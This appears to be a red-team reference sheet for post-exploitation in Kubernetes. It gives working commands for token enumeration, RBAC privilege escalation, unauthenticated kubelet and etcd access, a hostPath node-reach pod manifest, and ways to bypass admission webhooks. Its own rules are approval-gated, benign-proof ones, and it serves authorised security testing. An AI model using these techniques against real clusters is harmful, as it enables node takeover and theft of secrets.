# Kubernetes attack reference
# Post-ex, approval-gated. Benign proof (can-i + one read/list). No workload disruption. Redact tokens. Cleanup.

## From inside a pod
```
# Service account token + CA:
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
APISERVER=https://kubernetes.default.svc
kubectl --token=$TOKEN auth can-i --list                 # THE key enum: what can this SA do?
# dangerous positives: create pods, pods/exec, get/list secrets, create clusterrolebindings, * on *
```

## RBAC privesc paths (benign proof = can-i + one action, then clean up)
```
# can-i create pods  -> create a pod that mounts the host fs / hostPID, read a node marker, DELETE the pod:
#   (pod spec: volumes hostPath / : /host ; command reads /host/etc/hostname)  -> then kubectl delete pod
# can-i get secrets  -> read ONE benign configmap/secret name (don't dump all)
# can-i create clusterrolebindings / escalate / bind  -> privesc to cluster-admin (demonstrate can-i, don't persist)
# can-i create pods/exec  -> exec into an existing pod
```

## Exposed components (unauth)
```
# Kubelet read/write API :10250 :
kubeletctl -i --server <node> pods ; kubeletctl -i --server <node> exec "id" -p <pod> -c <container>
# API server anonymous:  curl -k https://<api>:6443/api/v1/namespaces/default/pods   (anonymous-auth=true)
# etcd :2379 (no auth) -> read all secrets ; Dashboard with skip-login ; cAdvisor :4194
# kube-hunter --remote <ip>   (recon)
```

## Pod → node → cluster
A privileged / hostPID / hostPath pod = node root. From the node, read kubelet creds / other pod secrets
(demonstrate reach, don't harvest). Tools: `peirates`, `kube-hunter`, `kubeletctl`, `kdigger`.

## Safety
Benign: `can-i` + ONE read/list (or a single host marker for node reach). Delete any test pod. Never disrupt
workloads, never dump all secrets, never touch out-of-scope namespaces. Redact tokens to a fingerprint.

---

## Extended arsenal — can-i verb → benign-proof decision matrix

| `kubectl auth can-i <verb> <resource>` | What it grants | Benign proof (one action, then revert) |
|---|---|---|
| `create pods` | run arbitrary image, mount host | create a marker pod (hostPath ro), read a node file, `delete pod` |
| `create pods/exec` | shell into existing pods | `exec` one benign `id` in a TEST pod (no state change) |
| `get/list secrets` | read all secret material | list secret NAMES only; read ONE test secret, redact |
| `create secrets` | plant credentials | create a TEST secret, read it back, delete it |
| `create clusterrolebindings` / `bind` | self-grant cluster-admin | demonstrate `can-i` = yes; do NOT create the binding |
| `escalate` (on roles) | widen own role | `can-i` proof only — escalation is approval-gated |
| `impersonate users/groups` | act as another principal | `kubectl auth can-i --list --as=<test-sa>` (dry identity check) |
| `create serviceaccounts/token` | mint SA tokens (TokenRequest) | mint a TEST SA token, redact, delete the SA |
| `patch/update deployments` | alter workloads | `can-i` only — NO patch (workload disruption) |
| `create pods/portforward` | tunnel to pod services | port-forward a TEST pod, curl its own endpoint, stop |
| `get nodes/proxy` | reach kubelet via the API | one benign `/healthz` via node proxy (read) |
| `delete <any>` | destroy resources | `can-i` only — CATALOGUED, never fired |

---

## Extended arsenal — SA token & projected-volume enumeration

```
ls -la /var/run/secrets/kubernetes.io/serviceaccount/          # token, ca.crt, namespace
# Projected (bound) token carries an audience + expiry — decode the NON-secret claims, REDACT the raw token:
cut -d. -f2 /var/run/secrets/kubernetes.io/serviceaccount/token | base64 -d 2>/dev/null   # aud / exp / sa (claims only)
# Over-mounted tokens/secrets elsewhere in this pod (common misconfig):
mount | grep -E 'secret|serviceaccount|projected' ; find / -maxdepth 6 -name token 2>/dev/null
# Token fingerprint for the report:  wc -c < <token>  -> REDACTED (len N, prefix 4). Never store the raw value.
```

---

## Extended arsenal — exposed component deep read-only checks

```
### Kubelet :10250 (read) / :10255 (read-only port)
curl -sk https://<node>:10250/pods         | jq '.items[].metadata.name'        # pod inventory (authz permitting)
curl -sk https://<node>:10250/runningpods/ | jq '.items[].metadata.name'
curl -sk https://<node>:10250/healthz ; curl -sk https://<node>:10250/metrics | head   # benign reach
curl -s  http://<node>:10255/pods          | jq '.items[].metadata.name'        # read-only port (if enabled)
#   kubelet exec/run EXECUTE code in a pod -> approval-gated; the reads above are benign reach proofs.
```
```
### API-server anonymous discovery (read-only)
curl -sk https://<api>:6443/version                                             # version (benign)
curl -sk https://<api>:6443/api ; curl -sk https://<api>:6443/apis              # discovery docs
curl -sk https://<api>:6443/.well-known/openid-configuration                    # OIDC issuer (recon)
#   if anonymous-auth=true, discovery (and sometimes list) answers WITHOUT a token -> note it; names only.
curl -sk https://<api>:6443/api/v1/namespaces -H "Authorization: Bearer $TOKEN" | jq '.items[].metadata.name'  # ns names
```
```
### etcd :2379 — KEY-NAME reach proof, NEVER dump values
ETCDCTL_API=3 etcdctl --endpoints=https://<node>:2379 --cacert ca --cert c --key k endpoint health   # benign health
ETCDCTL_API=3 etcdctl ... get /registry/namespaces --prefix --keys-only | head  # KEY NAMES only (no values)
#   reading /registry/secrets/* VALUES = mass secret disclosure -> CATALOGUED-NOT-FIRED; keys-only suffices as proof.
```
```
### Dashboard / cAdvisor / kube-proxy
curl -sk https://<node>/   # Dashboard: if "Skip" login works it runs as the dashboard SA (NOTE it, don't act)
curl -s http://<node>:4194/containers/ | head          # cAdvisor container stats (read-only recon)
curl -s http://<node>:10249/proxyMode                  # kube-proxy mode/health
curl -s http://<node>:10250/metrics/cadvisor | head    # cadvisor via kubelet
```

---

## Extended arsenal — read-only secret & configmap enumeration (names only)

```
kubectl --token=$TOKEN get secrets    -A -o custom-columns=NS:.metadata.namespace,NAME:.metadata.name,TYPE:.type
kubectl --token=$TOKEN get configmaps -A -o custom-columns=NS:.metadata.namespace,NAME:.metadata.name
# Benign impact proof = read ONE scoped TEST secret, redact to a fingerprint (length only):
kubectl --token=$TOKEN get secret <TEST-secret> -o jsonpath='{.data.*}' | wc -c      # -> REDACTED (len N, prefix 4)
#   high-value types to NOTE by name+type (never bulk-decode): kubernetes.io/service-account-token,
#   kubernetes.io/dockerconfigjson, kubernetes.io/tls.
```

---

## Extended arsenal — admission control awareness (PSA / PSP / webhooks)

```
# What will block a privileged / hostPath / hostPID pod BEFORE you try one:
kubectl --token=$TOKEN get ns <ns> -o jsonpath='{.metadata.labels}'             # PSA: pod-security.kubernetes.io/enforce=restricted|baseline|privileged
kubectl --token=$TOKEN get validatingwebhookconfigurations,mutatingwebhookconfigurations -o name   # OPA/Kyverno/etc
kubectl --token=$TOKEN get psp 2>/dev/null                                      # legacy PodSecurityPolicy (<=1.25)
#   enforce=restricted blocks hostPath/privileged/hostPID -> the node-reach pod below is REJECTED = a control that holds.
#   privileged or absent label -> admitted. Probe WITHOUT creating anything via server-side dry-run:
kubectl --token=$TOKEN create -f node-reach-pod.yaml --dry-run=server           # server-side admission check, creates nothing
```

---

## Extended arsenal — benign node-reach pod (marker read, then delete)

```
cat > /tmp/nr.yaml <<'YAML'
apiVersion: v1
kind: Pod
metadata: { name: redstrike-nr, namespace: <test-ns> }
spec:
  restartPolicy: Never
  containers:
  - name: c
    image: <allowed-image>
    command: ["sh","-c","cat /host/etc/hostname; sleep 5"]      # host-only read = node-reach proof
    volumeMounts: [{ name: h, mountPath: /host, readOnly: true }]
  volumes: [{ name: h, hostPath: { path: / } }]
YAML
kubectl --token=$TOKEN apply -f /tmp/nr.yaml
kubectl --token=$TOKEN logs redstrike-nr                        # shows the NODE hostname (host read)
kubectl --token=$TOKEN delete pod redstrike-nr --now ; rm /tmp/nr.yaml          # cleanup (cleanup.md)
#   hostPID variant (read host init env): set spec.hostPID:true + command 'cat /proc/1/root/etc/hostname'. Delete after.
```

---

## Extended arsenal — benign-proof & token-redaction contract (k8s)

- Proof ceiling = a `can-i` positive + ONE read/list (names only) OR ONE host-marker read via a single test pod
  that is deleted immediately. No workload patch/scale/delete, no secret bulk-dump, no out-of-scope namespace.
- Every test pod / test SA / test secret created is removed; record in cleanup.md. Use server-side `--dry-run` to
  probe admission without creating anything.
- Tokens (SA, projected, etcd client, kubelet) → REDACT to `REDACTED (len N, prefix 4)`; decode only the
  non-secret claim set for evidence.
- Cluster-admin self-grant (clusterrolebindings / bind / escalate), kubelet or etcd WRITE, workload mutation, and
  resource deletion = CATALOGUED / approval-gated — demonstrate reachability with `can-i`, never execute.

---

## Extended arsenal — admission-controller depth (validating / mutating-webhook bypass & policy evasion)

Admission controllers (PSA, OPA/Gatekeeper, Kyverno, or a custom `ValidatingWebhookConfiguration`) are the gate
that is SUPPOSED to reject a privileged / hostPath / hostPID / `:latest` / unsigned-image pod. The high-yield move
is proving the gate does NOT actually cover the path you need — the finding is "admission is bypassable", shown
with `--dry-run=server` (which runs the real admission chain and creates NOTHING), never by landing a privileged pod.

### 1. Map the gate before testing it (read-only)
```
kubectl --token=$TOKEN get validatingwebhookconfigurations -o yaml   # the validating gate(s)
kubectl --token=$TOKEN get mutatingwebhookconfigurations  -o yaml    # the mutating gate(s)
kubectl --token=$TOKEN get ns <ns> -o jsonpath='{.metadata.labels}'  # PSA: pod-security.kubernetes.io/{enforce,audit,warn}
# For each webhook read, extract the FOUR fields that decide whether it covers you:
#   - rules: apiGroups/resources/operations/scope        (does it even match a Pod CREATE in this ns?)
#   - namespaceSelector / objectSelector                 (does a label EXCLUDE your ns/object from the gate?)
#   - failurePolicy: Ignore|Fail                         (Ignore = fail-OPEN when the webhook is unavailable)
#   - matchPolicy: Exact|Equivalent                      (Exact misses an equivalent apiVersion/subresource)
```

### 2. Bypass primitives (each PROVEN with `--dry-run=server`, creates nothing)
| Gap in the webhook config | Why it bypasses | Benign proof |
|---|---|---|
| `rules` omits a resource/subresource | gate matches `pods` but not `pods/ephemeralcontainers`, `deployments`→the pod template, or `pods/exec` | dry-run-create the UNMATCHED kind with the forbidden field |
| `namespaceSelector` / `objectSelector` label-scoped | a pod/ns carrying (or NOT carrying) the selector label skips the gate | dry-run in a ns whose labels fall outside the selector |
| `operations: ["CREATE"]` only | an UPDATE/PATCH that introduces the privileged field is not revalidated | dry-run a patch that adds `privileged:true` |
| `failurePolicy: Ignore` | if the webhook pod/Service is down/unreachable, admission FAILS OPEN | note the fail-open posture (config-level; do NOT DoS the webhook) |
| `matchPolicy: Exact` | request sent via an equivalent apiVersion/alias isn't matched | dry-run via the alternate group/version |
| Workload indirection | the gate checks Pods but a Deployment/Job/CronJob/ReplicaSet creates the pod from a template it doesn't inspect | dry-run-create the controller object with a privileged template |
```
# the canonical benign bypass check: run the REAL admission chain, create nothing
kubectl --token=$TOKEN create -f privileged-pod.yaml --dry-run=server     # Rejected = gate holds ; Created(dry) = BYPASS
#   repeat across: a workload wrapper (Deployment/Job), an un-selected namespace, pods/ephemeralcontainers.
#   A dry-run "created" result on a spec PSA/Gatekeeper/Kyverno SHOULD reject = the admission gap is proven.
```

### 3. Policy-engine evasion (OPA/Gatekeeper · Kyverno · PSA)
- **Constraint/policy coverage gaps:** `kubectl get constraints,constrainttemplates` (Gatekeeper) /
  `kubectl get cpol,pol` (Kyverno) — read each policy's `match` block. The evasion is the kind/namespace/label the
  policy's `match` DOESN'T cover (the mirror of the webhook `rules` gap): an `exclude` list (often `kube-system`
  and friends) you can land in, a policy scoped to `Pod` that a Deployment slips past, a regex/field check that a
  semantically-equivalent spelling evades (`hostPath` via a projected/CSI volume, a privileged-equivalent capability
  set like `SYS_ADMIN` instead of `privileged:true`, `:latest` via a digest, a root UID via an image default rather
  than `runAsUser:0`).
- **Audit-vs-enforce:** a Gatekeeper constraint with `enforcementAction: dryrun`/`warn`, or a Kyverno policy in
  `Audit` mode, or a PSA `warn`/`audit` label WITHOUT `enforce` — only logs, never blocks. `get` the mode: an
  audit-only policy on a sensitive control IS the finding (proven by the mode field; a dry-run create succeeds).
- **PSA `enforce` version pinning / exemptions:** `pod-security.kubernetes.io/enforce-version` pinned to an old
  level, or an AdmissionConfiguration `exemptions` (usernames/runtimeClasses/namespaces) that whitelists your
  principal/ns. Read it; landing in an exempt ns bypasses PSA entirely.

### 4. Runtime depth (after a pod exists — benign reach, no persistence)
- **Node reach via the kubelet from on-pod** and **projected-token over-mount** are covered in the earlier
  extended sections — pair them with the admission finding: "admission permits a hostPath pod" + "that pod reads the
  node filesystem" is the chain, each leg benignly proven (dry-run admission + the one host-marker read, pod deleted).
- **Ephemeral containers** (`kubectl debug`) and **`pods/exec`** can inject into an EXISTING pod without a Pod
  CREATE — so they dodge a CREATE-only admission rule entirely; `can-i create pods/ephemeralcontainers` + a benign
  `id` in a TEST pod proves the runtime path (no state change).
- **RuntimeClass / gVisor awareness:** note whether a sandboxed RuntimeClass is ENFORCED or merely available — a
  privileged pod that can opt OUT of the sandbox is an escape surface (hand the actual escape to `container-escape`).

### Admission-depth benign contract
- Prove every admission bypass with `--dry-run=server` (runs the real chain, creates nothing) or by READING the
  webhook/policy config (coverage gap, fail-open, audit-only). NEVER land a privileged/hostPath pod to "prove" the
  gap, and NEVER take the webhook offline to trigger fail-open (that is DoS — report the posture).
- The finding is the admission GAP (missing coverage / fail-open / audit-only / selector escape), evidenced by the
  config + one dry-run result. The downstream escape it enables routes to `container-escape`; cluster-admin
  self-grant stays `can-i`-only + approval-gated. Delete any TEST pod; redact tokens to a fingerprint.
